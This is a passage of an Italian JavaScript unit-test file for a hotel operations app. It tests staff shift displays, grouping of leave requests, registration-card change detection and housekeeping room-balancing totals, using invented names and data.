  var st = turniStatistiche(turniRipuliArchivio(arch), DEPTS.fo.members);
  ok('Abdalla e Abdelrahim sommati nelle statistiche', st.per['Abdelrahim A.'].notti, 2);
  ok('nell\'archivio letto non resta «Abdalla»', JSON.stringify(turniRipuliArchivio(arch)).indexOf('Abdalla'), -1);
  ok('nomi canonici: vince il turno non vuoto', JSON.stringify(_turniNomiCanonici({ 'Abdalla': '', 'Abdelrahim A.': 'NC' })), '{"Abdelrahim A.":"NC"}');
})();
ok('Anushka e Roberta sono le extra', _turnoExtraHK('Anushka') && _turnoExtraHK('roberta') && !_turnoExtraHK('Matarese A.'), true);
if (typeof renderDay === 'function') (function () {
  var box = { innerHTML: '' }, vq = document.querySelectorAll, vg = document.getElementById, wd = weekData;
  document.querySelectorAll = function (q) { return q === '.staff-area-mirror' ? [box] : vq.call(document, q); };
  try {
    var d = _turniSenzaEsclusi({ giorni: [{ label: 'Lun 30/11', date: '2026-11-30', shifts: {
      'Maddaloni M.': 'P', 'Presta P.': 'R', 'Abdelrahim A.': 'NC', 'Battaglia A.': 'BKF SOUL',
      'Matarese A.': 'SOUL', 'EXTRA A': '', 'EXTRA R': 'R', 'EXTRA': '200' } }] });
    weekData = d; renderDay(0);
    var h = box.innerHTML, ns = h.split('staff-grid')[0], carte = h.split('staff-dept-card');
    var carta = function (et) { return carte.filter(function (c) { return c.indexOf('>' + et + '<') >= 0; })[0] || ''; };
    ok('Abdelrahim nel Ricevimento',               /Abdelrahim/.test(carta('Ricevimento')) && !/Abdelrahim/.test(carta('Housekeeping')), true);
    ok('Battaglia nel Breakfast',                  /Battaglia/.test(carta('Breakfast')) && !/Battaglia/.test(carta('Housekeeping')), true);
    ok('Anushka e Roberta non sono «non in servizio»', /Anushka|Roberta/.test(ns), false);
    ok('Presta a riposo resta «non in servizio»',  /Presta/.test(ns), true);
    d.giorni[0].shifts.Roberta = 'SOUL N.'; renderDay(0);
    ok('Roberta in turno compare in Housekeeping', /Roberta/.test(box.innerHTML.split('staff-dept-card').filter(function (c) { return c.indexOf('>Housekeeping<') >= 0; })[0] || ''), true);
  } finally { document.querySelectorAll = vq; weekData = wd; }
})();

// ── Turno di oggi (28/11/2026, QM): settimana successiva già caricata, colori di riposo e ferie ──
sez('Turno di oggi: settimana successiva e colori (28/11/2026)');
ok('settimana che non è ancora cominciata',         _turnoFuturo([{ date: '2026-11-30' }], new Date('2026-11-28T10:00:00')) + ' / ' + _turnoFuturo([{ date: '2026-11-23' }], new Date('2026-11-28T10:00:00')), 'true / false');
if (typeof renderDay === 'function') (function () {
  var box = { innerHTML: '' }, vq = document.querySelectorAll, wd = weekData, prima = null;
  try { prima = localStorage.getItem(TURNI_STORICO_KEY); } catch (e) {}
  document.querySelectorAll = function (q) { return q === '.staff-area-mirror' ? [box] : vq.call(document, q); };
  var sett = function (lun, presta) { var gg = []; for (var i = 0; i < 7; i++) { var d = new Date(lun + 'T12:00:00'); d.setDate(d.getDate() + i);
    gg.push({ data: _turnoIso(d), shifts: { 'Presta P.': i === 0 ? presta : 'AC', 'Rossi T.': 'FERIE', 'Bianchi L.': 'MALATTIA' } }); } return gg; };
  try {
    localStorage.setItem(TURNI_STORICO_KEY, JSON.stringify({
      '2026-11-23': { dal: '2026-11-23', al: '2026-11-29', ts: 1, giorni: sett('2026-11-23', 'R') },
      '2026-11-30': { dal: '2026-11-30', al: '2026-12-06', ts: 2, giorni: sett('2026-11-30', 'CC') } }));
    weekData = _turnoCorrenteDaArchivio(new Date('2026-11-25T12:00:00')); _turnoVista = null;
    renderDay(0);
    ok('c\'è il pulsante per la settimana dopo',      /turnoSettimanaDopo\(true\)/.test(box.innerHTML), true);
    ok('riposo in rosso',                             /var\(--red-bg\);color:var\(--red\);">Riposo</.test(box.innerHTML), true);
    ok('ferie in arancio',                            /var\(--amber-bg\);color:var\(--amber\);">Ferie</.test(box.innerHTML), true);
    ok('malattia non è rossa come il riposo',         /var\(--red\);">Malattia</.test(box.innerHTML), false);
    turnoSettimanaDopo(true);
    ok('si passa alla settimana dopo',                /Lun 30\/11/.test(box.innerHTML) && /CC</.test(box.innerHTML), true);
    ok('e si torna a questa',                         /turnoSettimanaDopo\(false\)/.test(box.innerHTML), true);
    ok('weekData resta la settimana di oggi',         _turnoIso(weekData.giorni[0].date), '2026-11-23');
    turnoSettimanaDopo(false);
    ok('tornati alla settimana in corso',             /Lun 23\/11/.test(box.innerHTML) && _turnoVista === null, true);
    weekData = _turnoCorrenteDaArchivio(new Date('2026-12-02T12:00:00')); renderDay(0);
    ok('senza la settimana dopo, niente pulsante',    /turnoSettimanaDopo\(true\)/.test(box.innerHTML), false);
  } finally {
    document.querySelectorAll = vq; weekData = wd; _turnoVista = null;
    try { if (prima === null) localStorage.removeItem(TURNI_STORICO_KEY); else localStorage.setItem(TURNI_STORICO_KEY, prima); } catch (e) {}
  }
})();
ok('caricata la settimana dopo, resta quella in corso', /else if\(_turnoFuturo\(data\.giorni\)\)\{const cur=_turnoCorrenteDaArchivio\(\);/.test(String(loadWeekData)), true);

// ── Agenda (28/11/2026, QM): il testo degli impegni è in maiuscoletto (solo aspetto) ──
sez('Agenda: impegni in maiuscoletto (28/11/2026)');
ok('il testo dell\'impegno sta nel contenitore del maiuscoletto', /<span class="ag-tt">chiamare Rossi<\/span>/.test(_agRiga({ id: 'x1', giorno: '2026-11-28', testo: 'chiamare Rossi' }, false)), true);
ok('il testo salvato non si tocca', /chiamare Rossi/.test(_agRiga({ id: 'x1', giorno: '2026-11-28', testo: 'chiamare Rossi' }, false)), true);

// ── Preferenze Turnazione (28/11/2026, QM): giorni di fila sono una richiesta sola ──
sez('Preferenze: richieste di fila contano una volta (28/11/2026)');
(function () {
  var R = function (g, p) { return { nome: 'Rossi Prova', reparto: 'Reception', giornoRichiesto: g, preferenza: p }; };
  ok('ferie 1, 2, 3 e 4 maggio: una richiesta',      _tpBlocchi([R('01/05/2026', 'FERIE'), R('02/05/2026', 'FERIE'), R('03/05/2026', 'FERIE'), R('04/05/2026', 'FERIE')]).length, 1);
  ok('riposo 8 e 9 ottobre: una richiesta',          _tpBlocchi([R('09/10/2026', 'RIPOSO'), R('08/10/2026', 'riposo')]).length, 1);
  ok('e dice dal/al e quanti giorni',                (function (b) { return b.da.giornoRichiesto + '>' + b.a.giornoRichiesto + ' ' + b.giorni; })(_tpBlocchi([R('09/10/2026', 'RIPOSO'), R('08/10/2026', 'RIPOSO')])[0]), '08/10/2026>09/10/2026 2');
  ok('giorni non di fila: due richieste',            _tpBlocchi([R('08/10/2026', 'RIPOSO'), R('10/10/2026', 'RIPOSO')]).length, 2);
  ok('riposo e ferie di fila: una richiesta',        _tpBlocchi([R('08/10/2026', 'RIPOSO'), R('09/10/2026', 'FERIE')]).length, 1);
  ok('8/10 riposo, 9/10 ferie, 10/10 riposo: una',   _tpBlocchi([R('10/10/2026', 'RIPOSO'), R('08/10/2026', 'RIPOSO'), R('09/10/2026', 'FERIE')]).length, 1);
  ok('e si legge RIPOSO + FERIE',                    _tpBlocchi([R('10/10/2026', 'RIPOSO'), R('08/10/2026', 'RIPOSO'), R('09/10/2026', 'FERIE')])[0].preferenza, 'RIPOSO + FERIE');
  // Dal 30/11/2026 (QM) qualsiasi richiesta su giorni consecutivi e' una sola, non solo riposo e ferie.
  ok('chiusura e riposo di fila: una richiesta',     _tpBlocchi([R('08/10/2026', 'CHIUSURA'), R('09/10/2026', 'RIPOSO')]).length, 1);
  ok('e si legge CHIUSURA + RIPOSO',                 _tpBlocchi([R('09/10/2026', 'RIPOSO'), R('08/10/2026', 'CHIUSURA')])[0].preferenza, 'CHIUSURA + RIPOSO');
  ok('aperture 8, 9 e 10: una richiesta di 3 giorni', (function (b) { return b.length + ' ' + b[0].giorni; })(_tpBlocchi([R('08/10/2026', 'APERTURA'), R('09/10/2026', 'APERTURA'), R('10/10/2026', 'APERTURA')])), '1 3');
  ok('apertura 8, ferie 9, chiusura 10: una',        _tpBlocchi([R('10/10/2026', 'CHIUSURA'), R('08/10/2026', 'APERTURA'), R('09/10/2026', 'FERIE')]).length, 1);
  ok('apertura 8 e chiusura 10 (non di fila): due',  _tpBlocchi([R('08/10/2026', 'APERTURA'), R('10/10/2026', 'CHIUSURA')]).length, 2);
  ok('stesso giorno scritto due volte: una',         _tpBlocchi([R('08/10/2026', 'RIPOSO'), R('08/10/2026', 'RIPOSO')]).length, 1);
  ok('a cavallo del mese: una',                      _tpBlocchi([R('31/10/2026', 'FERIE'), R('01/11/2026', 'FERIE')]).length, 1);
  // Elenco ordinato (30/11/2026, QM): data · tipo breve · nota, e i giorni di ogni tipo nel blocco misto.
  var Q = function (l) { var q = _tpRichiestaRiga(_tpBlocchi(l)[0]); return q.quando + ' | ' + q.parti.map(function (p) { return p.tipo + (p.giorni ? ' ' + p.giorni : ''); }).join(' · ') + ' | ' + q.nota; };
  var F = function (g, p, m) { var r = R(g, p); r.motivazione = m; return r; };
  ok('riga: un giorno solo, senza RECEPTION',        Q([R('05/11/2026', 'RECEPTION APERTURA')]), '05/11/2026 | Apertura | ');
  ok('riga: ferie 1–5 e riposo 6',                   Q([R('06/12/2026', 'RIPOSO'), R('01/12/2026', 'GIORNO DI FERIE ANTICIPATO'), R('02/12/2026', 'GIORNO DI FERIE ANTICIPATO'), R('03/12/2026', 'GIORNO DI FERIE ANTICIPATO'), R('04/12/2026', 'GIORNO DI FERIE ANTICIPATO'), R('05/12/2026', 'GIORNO DI FERIE ANTICIPATO')]), '01 – 06/12/2026 | Ferie 1–5 · Riposo 6 | ');
  ok('riga: apertura 22, riposo 23, con la nota',    Q([F('22/10/2026', 'RECEPTION APERTURA', 'compleanno'), R('23/10/2026', 'RIPOSO')]), '22 – 23/10/2026 | Apertura 22 · Riposo 23 | compleanno');
  ok('riga: due richieste lo stesso giorno',         Q([F('07/09/2026', 'RIPOSO', 'visita'), R('07/09/2026', 'RECEPTION APERTURA')]), '07/09/2026 | Riposo · Apertura | visita');
  ok('riga: tutte ferie, i giorni non si ripetono',  Q([R('01/05/2026', 'FERIE'), R('02/05/2026', 'FERIE')]), '01 – 02/05/2026 | Ferie | ');
  ok('riga: a cavallo del mese',                     Q([R('31/10/2026', 'FERIE'), R('01/11/2026', 'FERIE')]), '31/10 – 01/11/2026 | Ferie | ');
  ok('riga: a cavallo dell\'anno',                   Q([R('31/12/2026', 'FERIE'), R('01/01/2027', 'FERIE')]), '31/12/2026 – 01/01/2027 | Ferie | ');
  ok('riga: un tipo che non conosciamo resta leggibile', Q([R('05/11/2026', 'RECEPTION SPEZZATO')]), '05/11/2026 | Spezzato | ');
  // Settimana prossima del 16/11/2026 = 23–29/11; tre mesi prima = 23/08–22/11.
  var dati = [R('01/09/2026', 'FERIE'), R('02/09/2026', 'FERIE'), R('03/09/2026', 'FERIE'), R('08/10/2026', 'RIPOSO'), R('09/10/2026', 'RIPOSO'),
              R('24/11/2026', 'RIPOSO'), R('25/11/2026', 'RIPOSO')];
  var c = _tpConsuntivo(dati, 'tutti', new Date(2026, 10, 16));
  ok('nel riepilogo: 2 richieste nei tre mesi, non 5', c.righe[0].tot, 2);
  ok('e 1 nella settimana prossima, non 2',         c.righe[0].sett, 1);
})();

// ── Turno di oggi (28/11/2026, QM): la ditta della Boutique non compare ──
sez('Turno di oggi: senza la ditta (28/11/2026)');
if (typeof renderDay === 'function') (function () {
  var box = { innerHTML: '' }, vq = document.querySelectorAll, wd = weekData, tv = _turnoVista;
  document.querySelectorAll = function (q) { return q === '.staff-area-mirror' ? [box] : vq.call(document, q); };
  try {
    _turnoVista = null;
    weekData = _turniSenzaEsclusi({ giorni: [{ label: 'Lun 30/11', date: '2026-11-30', shifts: {
      'Matarese A.': 'SOUL', 'EXTRA': '200', 'Extra Maria': 'R', 'Presta P.': 'AC' } }] });
    renderDay(0);
    ok('la ditta non è in Housekeeping',            /Ditta/.test(box.innerHTML), false);
    ok('Matarese sì',                               /Matarese/.test(box.innerHTML), true);
  } finally { document.querySelectorAll = vq; weekData = wd; _turnoVista = tv; }
})();

// ---------------------------------------------------------------------------
sez('Registration card: «nuova» e «spostata» si decidono sul file Prenotazioni precedente (28/11/2026)');
// Il QM: «molte card dicono nuova prenotazione ma non è vero». Prima si confrontavano i NOMI con le
// card in memoria su quel computer; ora il CODICE della prenotazione col file precedente sul cloud.
// Nomi e codici inventati.
(function () {
  var ora = Date.UTC(2026, 10, 28, 10, 0, 0);
  var prec = { ts: ora - 3 * 3600000, righe: [
    { codice: 'ab 123', ospite: 'Rossi Mario', camera: 'Art 3', arrivo: '2026-11-28', partenza: '2026-12-01' },
    { codice: 'CD456',  ospite: 'Bianchi Anna', camera: 'Art 10', arrivo: '2026-11-28', partenza: '2026-12-02' },
    { ospite: 'Verdi Luca', camera: '101', arrivo: '2026-11-28', partenza: '2026-11-30' }   // file senza codici
  ] };
  var g = [
    { codice: 'AB123', nome: 'Mario Rossi', _ospite: 'Rossi Mario', camera: 'Art 3' },          // c'era: non nuova
    { codice: 'CD456', nome: 'Anna Bianchi', _ospite: 'Bianchi Anna', camera: 'Art 12' },        // spostata
    { codice: 'EF789', nome: 'Sara Neri', _ospite: 'Neri Sara', camera: '205' },                 // nuova
    { codice: '', nome: 'Luca Verdi', _ospite: 'Verdi Luca', camera: '101' },                    // per nome: c'era
    { codice: 'GH000', nome: 'Ugo Pini', _ospite: 'Pini Ugo', camera: '102', isNew: true }        // segno vecchio da togliere? no: è nuova
  ];
  var r = _rcSegnaNovita(g, prec, ora);
  ok('stesso codice (anche con spazi diversi): non è nuova',    !!(r[0].isNew || r[0].roomChanged), false);
  ok('stesso codice, camera diversa: spostata',                  r[1].roomChanged === true && r[1].prevCamera === 'Art 10' && !r[1].isNew, true);
  ok('codice che non c\'era: nuova',                              r[2].isNew, true);
  ok('senza codice si cerca per nome',                           !!(r[3].isNew || r[3].roomChanged), false);
  // Un segno rimasto da un confronto vecchio non deve sopravvivere a quello nuovo.
  var g2 = [{ codice: 'AB123', nome: 'Mario Rossi', _ospite: 'Rossi Mario', camera: 'Art 3', isNew: true }];
  ok('un vecchio «nuova» si toglie se il codice c\'era',          !!_rcSegnaNovita(g2, prec, ora)[0].isNew, false);
  ok('caricamento precedente di oltre 36 ore: nessun confronto', _rcSegnaNovita(g, { ts: ora - 40 * 3600000, righe: prec.righe }, ora), null);
  ok('nessun caricamento precedente: nessun confronto',          _rcSegnaNovita(g, null, ora), null);
  ok('caricamento precedente vuoto: nessun confronto',           _rcSegnaNovita(g, { ts: ora, righe: [] }, ora), null);
})();

// ---------------------------------------------------------------------------
sez('Registration card divise per struttura (28/11/2026)');
// Le card si mostrano a gruppi, ma stampa e selezione usano l'indice nell'elenco unico: i gruppi
// devono contenere gli indici GIUSTI, tutti e una volta sola. Nomi inventati.
(function () {
  var g = [{ struttura: 'BH' }, { struttura: 'SA' }, { struttura: 'sa' }, { struttura: '' }, { struttura: 'SL' }, { struttura: 'BH' }];
  var gr = _rcGruppi(g);
  ok('ordine: SoulArt, Boutique, San Liborio, poi le altre', gr.map(function (x) { return x.cod; }).join(','), 'SA,BH,SL,_');
  ok('ogni gruppo ha i suoi indici, nell\'ordine dell\'elenco', gr.map(function (x) { return x.idx.join('-'); }).join(','), '1-2,0-5,4,3');
  ok('nessuna card persa o doppia', gr.reduce(function (t, x) { return t + x.idx.length; }, 0), g.length);
  ok('struttura mancante: «Altre camere»', gr[3].nome, 'Altre camere');
  ok('elenco vuoto: nessun gruppo', _rcGruppi([]).length, 0);
})();

// ---------------------------------------------------------------------------
sez('Bilanciamento Camere: numero nel menu (29/11/2026)');
// Il numero accanto a «Bilanciamento Camere» conta i giorni dei prossimi tre con le partenze
// sbilanciate e una mossa possibile — gli stessi dell'avviso dentro la vista. Camere inventate.
(function () {
  var _piano = pianoData, _oggi = pianoGetGiornoIdx, _get = document.getElementById, _firma = _hkNavFirma;
  var base = new Date(); base.setHours(12, 0, 0, 0);
  var G = [0, 1, 2, 3, 4, 5, 6].map(function (i) {
    var d = new Date(base); d.setDate(base.getDate() + i);
    return { label: 'G' + i, data: String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/' + d.getFullYear(),
             soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] }, boutique: { partenze: [], fermate: [], cambi: [], arrivi: [] },
             liborio: { partenze: [], fermate: [], cambi: [], arrivi: [] } };
  });
  // Altre: Art 14, 15, 17 arrivano G1 e partono G2 (0 contro 3, domani l'altro). Matarese: Art 5 vuota.
  ['Art 14', 'Art 15', 'Art 17'].forEach(function (r) { G[1].soulart.arrivi.push(r); G[2].soulart.partenze.push(r); });
  var P = { _ts: 1, stampato: G[0].data, giorni: G, incArr: [], incPar: [],
            tipi: { 'Art 5': 'AS DLX DP', 'Art 14': 'AS DLX DP', 'Art 15': 'AS DLX DP', 'Art 17': 'AS DLX DP' } };
  var b = { textContent: '', style: { display: 'none' }, title: '' };
  document.getElementById = function (id) { return id === 'rdNavBadge' ? b : _get.call(document, id); };
  pianoGetGiornoIdx = function () { return 0; };
  try {
    _hkNavFirma = '';
    _hkNavBadge(P, P);
    ok('un giorno da sistemare: il numero c\'e\'', b.textContent + '|' + b.style.display, '1|');
    ok('il suggerimento dice quale', /G2/.test(b.title), true);
    ok('e il Piano di prima torna al suo posto', pianoData === _piano, true);
    // Stesso Piano, nessun cambiamento: il conto non si rifa' (costa), il numero resta.
    var chiamate = 0, _g = _hkGiorniDaSistemare;
    _hkGiorniDaSistemare = function () { chiamate++; return _g(); };
    _hkNavBadge(P, P);
    ok('senza cambiamenti non ricalcola', chiamate, 0);
    // Piano nuovo, bilanciato (nessuna partenza): il numero sparisce.
    var G2 = G.map(function (g) { return { label: g.label, data: g.data, soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] }, boutique: g.boutique, liborio: g.liborio }; });
    var P2 = { _ts: 2, stampato: P.stampato, giorni: G2, incArr: [], incPar: [], tipi: P.tipi };
    _hkNavBadge(P2, P2);
    ok('Piano bilanciato: il numero sparisce', b.style.display, 'none');
    _hkGiorniDaSistemare = _g;
  } finally {
    document.getElementById = _get; pianoGetGiornoIdx = _oggi; pianoData = _piano; _hkNavFirma = _firma;
  }
})();

// ---------------------------------------------------------------------------
sez('Anno della settimana del planning: un lunedì ha già l\'anno giusto (29/11/2026)');
// Il 29/11/2026 la settimana 29/12/2025 (lunedì, caricata a ritroso) diventava 29/12/2026: a 30
// giorni esatti la regola «mai oltre 30 giorni nel futuro» non scattava. Ora una settimana che
// comincia di lunedì non si sposta; un anno sbagliato non può dare un lunedì.
(function () {
  var giorni = function (y, m, d, n) { var a = []; for (var i = 0; i < n; i++) a.push(new Date(y, m, d + i, 12)); return a; };
  var iso = function (x) { return x.getFullYear() + '-' + String(x.getMonth() + 1).padStart(2, '0') + '-' + String(x.getDate()).padStart(2, '0'); };
  ok('la settimana 29/12/2025 resta nel 2025', iso(_annoSettimana(giorni(2025, 11, 29, 7))[0]), '2025-12-29');
  // Una settimana vicina a oggi letta con l'anno prima: non è un lunedì, si corregge come sempre.
  var o = new Date(); o.setHours(12, 0, 0, 0);
  var lun = new Date(o); lun.setDate(o.getDate() + ((8 - o.getDay()) % 7 || 7));   // il prossimo lunedì
  var sbagliata = giorni(lun.getFullYear() - 1, lun.getMonth(), lun.getDate(), 7);
  ok('il caso di prova non è un lunedì', sbagliata[0].getDay() !== 1, true);
  ok('anno sbagliato: torna alla settimana giusta', iso(_annoSettimana(sbagliata)[0]), iso(lun));
  ok('date vuote: nessun errore', _annoSettimana([null, null]).length, 2);
  // Nell'archivio: la settimana di dicembre 2025 resta fuori (prima dell'inizio), anche a fine 2026.
  ok('archivio: la settimana 29/12/2025 non diventa dicembre 2026',
     Object.keys(turniRipuliArchivio({ '2025-12-29': { giorni: [{ data: '2025-12-29', shifts: { 'Perez L.': 'AC' } }, { data: '2025-12-30', shifts: {} }] } })).join(), '');
})();

// ---------------------------------------------------------------------------
sez('Bilanciamento Camere: partenze pesate per tipologia (29/11/2026)');
// Il QM: «se una ha tre suite in partenza e l'altra 5 superior, quella che ne ha 5 non dice niente».
// Si usano i pesi già calcolati del carico (2 / 2,5): una suite vale 1,25 partenze. Camere inventate.
(function () {
  var _piano = pianoData, _oggi = pianoGetGiornoIdx;
  var base = new Date(); base.setHours(12, 0, 0, 0);
  var fai = function (mat) {
    var G = [0, 1, 2, 3, 4, 5, 6].map(function (i) {
      var d = new Date(base); d.setDate(base.getDate() + i);
      return { label: 'G' + i, data: String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/' + d.getFullYear(),
               soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] }, boutique: { partenze: [], fermate: [], cambi: [], arrivi: [] },
               liborio: { partenze: [], fermate: [], cambi: [], arrivi: [] } };
    });
    mat.concat(['Art 14', 'Art 15', 'Art 16', 'Art 17', 'Art 18']).forEach(function (r) { G[1].soulart.arrivi.push(r); G[2].soulart.partenze.push(r); });
    var tipi = {}; ['Art 1', 'Art 2', 'Art 3'].forEach(function (r) { tipi[r] = 'JS'; });
    ['Art 4', 'Art 5', 'Art 6', 'Art 7', 'Art 14', 'Art 15', 'Art 16', 'Art 17', 'Art 18'].forEach(function (r) { tipi[r] = 'AS SUP'; });
    return { stampato: G[0].data, giorni: G, incArr: [], incPar: [], tipi: tipi };
  };
  pianoGetGiornoIdx = function () { return 0; };
  try {
    pianoData = fai(['Art 1', 'Art 2', 'Art 3']);
    var s = hkSuggestMoves(3);
    ok('i numeri veri restano 3 · 5', s.giorni[2].pM + ' · ' + s.giorni[2].pA, '3 · 5');
    ok('3 suite contro 5 Superior: non è da sistemare', s.sbilanciati.length, 0);
    ok('le partenze pesate: 3,75 contro 5', s.giorni[2].qM + '|' + s.giorni[2].qA, '3.75|5');
    pianoData = fai(['Art 4', 'Art 5', 'Art 6']);
    s = hkSuggestMoves(3);
    ok('3 Superior contro 5 Superior: da sistemare come prima', s.sbilanciati.map(function (g) { return g.i; }).join(), '2');
    ok('una suite vale 1,25 partenze', _hkPesoPart('Art 1') + '|' + _hkPesoPart('Art 4'), '1.25|1');
  } finally { pianoData = _piano; pianoGetGiornoIdx = _oggi; }
})();

// ---------------------------------------------------------------------------
sez('Bilanciamento Camere: San Liborio nel riepilogo del mese (29/11/2026)');
// Il QM: le Altre con San Liborio hanno 12 camere, Matarese 11; San Liborio è spesso vuota.
// «Andata» = sigla o scopino nella riga LIBORIO dell'Operativa HKP; LIB, ND, NE e vuota no.
(function () {
  var d = { 'camere:32_1': 'AM', 'camere:32_2': 'LIB', 'camere:32_3': 'nd', 'camere:32_4': 'RP',
            'camere:32_5': 'NE', 'camere:32_6': 'RI/TI', 'camere:31_7': 'AM', 'camere:32_9': 'AM' };
  ok('andata: sigle e scopino, non LIB/ND/NE', _hkLiborioAndata(d, '2026-11', 8).join(), '1,4,6');
  ok('si ferma al giorno indicato', _hkLiborioAndata(d, '2026-11', 3).join(), '1');
  ok('senza limite: tutto il mese', _hkLiborioAndata(d, '2026-11').join(), '1,4,6,9');
  ok('la riga di San Liborio è la 32', HKP_ROOMS.sa.camere.reduce(function (t, g) { return t.concat(g.list); }, []).indexOf('LIBORIO'), HKP_RIGA_LIBORIO);
  // Riepilogo: con San Liborio salvato a parte in OGNI giorno il confronto va sulle sole Art.
  var prima = null; try { prima = localStorage.getItem(HK_MESE_KEY); } catch (e) {}
  var oggi = new Date(2026, 11, 3, 12), _sto = HK_MESE_STORICO;
  try {
    HK_MESE_STORICO = {};   // dicembre 1-5 ricostruito (09/12/2026): qui no
    localStorage.setItem(HK_MESE_KEY, JSON.stringify({ '2026-12-01': { m: 3, a: 5, l: 1 }, '2026-12-02': { m: 4, a: 4, l: 0 } }));
    var t = _hkMeseTotali(oggi, { giorni: [] });
    ok('dicembre: San Liborio salvato ogni giorno → completo', t.completo + '|' + t.L + '|' + t.A, 'true|1|9');
    localStorage.setItem(HK_MESE_KEY, JSON.stringify({ '2026-12-01': { m: 3, a: 5 }, '2026-12-02': { m: 4, a: 4, l: 0 } }));
    ok('un giorno senza San Liborio a parte → resta sui totali', _hkMeseTotali(oggi, { giorni: [] }).completo, false);
  } finally { HK_MESE_STORICO = _sto; try { if (prima === null) localStorage.removeItem(HK_MESE_KEY); else localStorage.setItem(HK_MESE_KEY, prima); } catch (e) {} }
})();

// ---------------------------------------------------------------------------
sez('Bilanciamento Camere: il totale del mese conta solo fino a oggi (29/11/2026)');
// QM: «totale mese conta sempre fino al giorno corrente, non fare previsioni sui giorni successivi».
(function () {
  var prima = null, _piano = pianoData; try { prima = localStorage.getItem(HK_MESE_KEY); } catch (e) {}
  var o = new Date(); o.setHours(12, 0, 0, 0);
  var iso = function (d) { return d.getFullYear() + '-' + String(d.getMonth() + 1).padStart(2, '0') + '-' + String(d.getDate()).padStart(2, '0'); };
  var dmy = function (d) { return String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/' + d.getFullYear(); };
  var dom = new Date(o); dom.setDate(o.getDate() + 1);
  try {
    var _sto = HK_MESE_STORICO; HK_MESE_STORICO = {};   // i giorni ricostruiti di novembre 2026 qui no
    var m = {}; m[iso(o)] = { m: 7, a: 9, l: 0 }; localStorage.setItem(HK_MESE_KEY, JSON.stringify(m));
    var vuoto = { partenze: [], fermate: [], cambi: [], arrivi: [] };
    // Domani, se è nello stesso mese, ha partenze nel Piano: non devono entrare nel totale.
    pianoData = { giorni: [{ label: 'Oggi', data: dmy(o), soulart: vuoto, boutique: vuoto, liborio: vuoto },
                           { label: 'Domani', data: dmy(dom), soulart: { partenze: ['Art 4', 'Art 5', 'Art 6'], fermate: [], cambi: [], arrivi: [] }, boutique: vuoto, liborio: vuoto }] };
    var h = renderHkWeekViewContainer();
    var blocco = h.slice(h.indexOf('Totale mese'));
    // Dal 29/11/2026 (QM: «mi interessano le persone, non i gruppi di camere») niente Matarese / Altre.
    var aside = h.slice(h.indexOf('side-split-aside'));
    ok('Totale settimana e mese: niente gruppi di camere', /Altre|Bilanciamento</.test(aside), false);
    ok('il totale del mese c\'è ancora', /Totale mese/.test(aside), true);
    ok('e non quelli di domani dal Piano (10)', />10</.test(blocco), false);
    ok('niente «Ancora da fare»', /Ancora da fare/.test(h), false);
  } finally { HK_MESE_STORICO = _sto;
    pianoData = _piano;
    try { if (prima === null) localStorage.removeItem(HK_MESE_KEY); else localStorage.setItem(HK_MESE_KEY, prima); } catch (e) {}
  }
})();

// ---------------------------------------------------------------------------
sez('Bilanciamento Camere: San Liborio pesa come le Junior Suite (29/11/2026)');
// QM: la cameriera esce dall'albergo, cambia edificio, porta la biancheria pulita e riporta la sporca.
ok('partenza 2,5 e fermata 1,5 come le JS', hkRoomWeight('Liborio', true) + '|' + hkRoomWeight('Liborio', false), hkRoomWeight('Art 1', true) + '|' + hkRoomWeight('Art 1', false));
ok('nelle partenze pesate vale 1,25', _hkPesoPart('Liborio'), 1.25);
ok('una camera normale resta 2 e 1', hkRoomWeight('Art 5', true) + '|' + hkRoomWeight('Art 5', false), '2|1');

// ---------------------------------------------------------------------------
sez('Bilanciamento Camere: Totale mese anche dei mesi passati (08/12/2026)');
(function(){
  const salva=_hkMeseSel;
  try{
    const r=String(renderHkWeekViewContainer);
    ok('la tabella del mese usa il mese scelto',      /_hkIndicePersone\(p1Sel,fineSel\)/.test(r)&&!/_hkIndicePersone\(p1,oggi\)/.test(r), true);
    ok('mese passato: niente Piano della settimana',  /_hkMeseTotali\(fineSel,_hkMeseSel\?\{giorni:\[\]\}/.test(r), true);
    const st=_hkMeseStampaHtml('2026-11',[{sigla:'XX',nome:'Prova <b>',gg:4,part:5.5,ferm:3,car:14,idx:3.5},{sigla:'YY',nome:'Altra',gg:1,part:1,ferm:2,car:4,idx:4}],'');
    ok('stampa: mese nel titolo',                      /novembre 2026/.test(st), true);
    ok('stampa: totale reparto partenze e fermate',    /Totale reparto<\/td><td><\/td><td>6,5<\/td><td>5<\/td>/.test(st), true);
    ok('stampa: nomi passati da _esc',                 /Prova &lt;b&gt;/.test(st)&&!/Prova <b>/.test(st), true);
    ok('stampa: indice anche con 1 giorno (13/12/2026)', /Altra<\/td><td[^>]*>1<\/td><td[^>]*>1<\/td><td[^>]*>2<\/td><td[^>]*>4[,<]/.test(st), true);
    _hkMeseSel=null;hkMeseNav(-1);
    const o=new Date();const p=new Date(o.getFullYear(),o.getMonth()-1,1,12);
    const atteso=p.getFullYear()+'-'+String(p.getMonth()+1).padStart(2,'0');
    ok('‹ porta al mese prima',                       _hkMeseSel, atteso<HK_PERS_DAL_MESE?null:atteso);
    _hkMeseSel=HK_PERS_DAL_MESE;hkMeseNav(-1);
    ok('prima di novembre 2026 non si va',            _hkMeseSel, HK_PERS_DAL_MESE);
    _hkMeseSel=atteso;hkMeseNav(1);
    ok('› dal mese scorso torna al mese in corso',    _hkMeseSel, null);
  }finally{_hkMeseSel=salva;}
})();

// ---------------------------------------------------------------------------
sez('Bilanciamento Camere: il carico già fatto nel mese conta, con gli indici (05/12/2026)');
(function(){
  const L=(sigla,car,gg)=>({sigla,car,gg,idx:car/gg});
  // Matarese 14,3 in 3 giorni, Cavaliere 13,7 in 3 giorni (la schermata del QM): circa +1,8.
  ok('scarto del mese dagli indici',                 Math.round(_hkMeseScarto([L('AM',42.9,3),L('LC',41.1,3)])*10)/10, 1.8);
  ok('scarto: altre in più → negativo',              _hkMeseScarto([L('AM',30,3),L('LC',45,3)])<0, true);
  ok('scarto: media pesata delle altre',             Math.round(_hkMeseScarto([L('AM',30,3),L('LC',30,3),L('RO',20,1)])*100)/100, Math.round((10-50/4)*3*100)/100);
